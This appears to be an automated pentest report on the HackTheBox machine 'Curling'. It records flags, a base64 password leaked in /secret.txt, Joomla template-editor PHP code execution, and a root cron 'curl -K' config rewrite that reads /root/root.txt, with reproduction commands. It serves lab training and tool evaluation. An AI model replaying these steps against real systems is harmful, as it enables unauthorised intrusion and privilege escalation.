# Curling (HTB machine 160)

- **Difficulty** 43 (Easy), Linux
- **Started** 2026-11-27T09:45:22Z, IP `10.129.138.93`
- **ArTeX task** 119
- **User flag** `0c690a5de67a2912319114c5211da198` — accepted
- **Root flag** `d9e7979fb1eedfc2cf8d2c2fc101db04` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 106 blobs referencing `10.129.138.93`.
- ArTeX task `119`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Joomla admin credentials exposed in /secret.txt leading to template-edit RCE (www-data shell) (finding #235, `information_disclosure / remote code execution`)
  - **high** — Root cron runs curl -K on floris-writable admin-area/input allowing root file read (root.txt) (finding #236, `privilege escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.93, TCP/80 (Apache/2.4.29 (Ubuntu)), Joomla 3.8 (per /README.txt and /administrator/manifests/files/joomla.xml). (finding #235)
- Exposed file: GET /secret.txt (17-byte static text, last modified 2018-05-22). (finding #235)
- Admin surface: /administrator/index.php (login form with CSRF token) and option=com_templates template editor. (finding #235)
- Template/parameter: view=template&id=503&file=... (beez3), tasks template.createFile (params name, type) and template.apply (param jform[source]). (finding #235)
- Writable code location: /templates/beez3/ (created /templates/beez3/shell.php). (finding #235)
- Credential affected: Joomla super user floris / <password omitted>!. (finding #235)
- Asset: 10.129.138.93 (HTB "Curling", Linux, Joomla 3.8 on port 80, SSH on 22). (finding #236)
- Vulnerable component: root-context scheduled curl -K job consuming /home/floris/admin-area/input. (finding #236)
- Exposed objects: /home/floris/admin-area/input (0660 root:<redacted>, group-writable) and the resulting /home/floris/admin-area/report (0660 root:<redacted>). (finding #236)
- Preconditions: any principal in group floris (here the floris account, reached via the leaked Joomla super-user credential floris:<password omitted>! → template RCE as www-data → decompression-chain password for floris, documented in finding #235). (finding #236)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #235 (high, `information_disclosure / remote code execution`) — Joomla admin credentials exposed in /secret.txt leading to template-edit RCE (www-data shell)**
- **Attack path:** http://10.129.138.93/secret.txt is served from the Joomla web root and contains Q3VybGluZzIwMTgh, the base64 encoding of the Joomla super-user password <password omitted>! (user floris). Using it against /administrator gives full admin access, and the Joomla template editor (com_templates, template id 503 / beez3) allows creating and editing a PHP file inside the web root, yielding unauthenticated-to-RCE command execution as www-data.
- **Reproduction / commands:** (1) Fetch the exposed secret and decode it: curl -s -i --noproxy '*' http://10.129.138.93/secret.txt # -> 200, body: Q3VybGluZzIwMTgh echo Q3VybGluZzIwMTgh | base64 -d # -> <password omitted>! (2) Fetch the admin login page, grab the 32-hex CSRF token (<input type="hidden" name="<32hex>" value="1" />), and POST the credentials: POST /administrator/index.php username=floris&passwd=<redacted><token>=1 # -> 200, response contains "logout" => authenticated (3) List templates and note ...view=template&id=503&file=aG9tZQ== (beez3). GET that editor page to obtain a second CSRF token. (4) Create a PHP file in the template via the file-manager task (file is base64 of the current directory index.php, name/type define the new file): POST /administrator/index.php?option=com_templates&task=template.createFile&id=503&file=aW5kZXgucGhw …

**Finding #236 (high, `privilege escalation`) — Root cron runs curl -K on floris-writable admin-area/input allowing root file read (root.txt)**
- **Attack path:** On the HTB host 10.129.138.93 ("Curling"), a root-context scheduled task executes curl -K /home/floris/admin-area/input — a curl config file that is owned by root but group-writable by the unprivileged user floris (-rw-rw---- 1 root floris). Because curl -K honours the url = directive and accepts the file:// scheme, any member of group floris can point the fetch at a root-only file; root's curl then writes that file's bytes into the co-located admin-area/report, which is also group-readable by floris. This was used to read /root/root.txt verbatim.
- **Reproduction / commands:** (1) Obtain a shell as floris on 10.129.138.93 (see finding #235 for the credential chain). (2) Confirm the setup: ls -la ~/admin-area/ # drwxr-x--- 2 root floris 4096 ... . # -rw-rw---- 1 root floris 30 ... input # -rw-rw---- 1 root floris 14236 ... report cat ~/admin-area/input # url = "http://127.0.0.1" report already holds the Joomla HTML page fetched from … (3) Back up the config and point it at a root-only file: cp ~/admin-area/input ~/input.bak printf 'url = "file:///root/root.txt"\n' > ~/admin-area/input (4) Wait for the next scheduler tick (~60 s), then read the output: date; ls -la ~/admin-area/report; head -c 300 ~/admin-area/report # Fri Nov 27 09:50:20 UTC 2026 # -rw-rw---- 1 root floris 33 Nov 27 09:50 admin-area/report # <hex omitted>

### Privilege escalation

- **Finding #235 (high) — Joomla admin credentials exposed in /secret.txt leading to template-edit RCE (www-data shell):** http://10.129.138.93/secret.txt is served from the Joomla web root and contains Q3VybGluZzIwMTgh, the base64 encoding of the Joomla super-user password <password omitted>! (user floris). Using it against /administrator gives full admin access, and the Joomla template editor (com_templates, template id 503 / beez3) allows creating and editing a PHP file inside the web root, yielding unauthenticated-to-RCE command execution as www-data.
- **Finding #236 (high) — Root cron runs curl -K on floris-writable admin-area/input allowing root file read (root.txt):** On the HTB host 10.129.138.93 ("Curling"), a root-context scheduled task executes curl -K /home/floris/admin-area/input — a curl config file that is owned by root but group-writable by the unprivileged user floris (-rw-rw---- 1 root floris). Because curl -K honours the url = directive and accepts the file:// scheme, any member of group floris can point the fetch at a root-only file; root's curl then writes that file's bytes into the co-located admin-area/report, which is …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 160).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=119` has status `done`, completed `2026-11-27T09:57:30.133566+00:00`.
- Findings recorded for this task: 2 (finding IDs #235, #236).
- Measured impact recorded in finding reports: #235: All measurements were executed live against the target on 2026-11-27 (proof basis: executed-live): 1 unauthenticated GET /secret.txt → HTTP 200, Content-Length: 17, body Q3VybGluZzIwMTgh → decodes to <password omitted>! (1 of 1 disclosure requests succeeded; /robots.txt was 404 … | #236: 1 of 1 payload variants attempted succeeded: rewriting admin-area/input to url = "file:///root/root.txt" caused root's curl to place the target file's contents into admin-area/report on the very next scheduler cycle. Result was a 33-byte root-owned report (mtime 2026-11-27 …

### Source references

- Queue entry: `notes/queue.json` (id 160, slug `curling-160`, state `solved`, retired `true`).
- Task record: `data/tasks/119/` (18 files; task name `HTB Curling (10.129.138.93)`).
- Local ARTEX task DB findings: #235, #236.
- Captured transcripts: `data/transcripts/conv-236.jsonl`, `data/transcripts/conv-237.jsonl`, `data/transcripts/exp119-planner.jsonl`, `data/transcripts/exp119-worker-i1539.jsonl`, `data/transcripts/exp119-worker-i1545.jsonl`, `data/transcripts/exp119-worker-i1548.jsonl`, `data/transcripts/exp119-worker-i1550.jsonl`, `data/transcripts/exp119-worker-i1552.jsonl`, `data/transcripts/exp119-worker-i1554.jsonl`, `data/transcripts/exp119-worker-i1555.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 106 blobs referencing `10.129.138.93`.
- Historical ARTEX run log: `.work/logs/box-160.log` (main checkout).
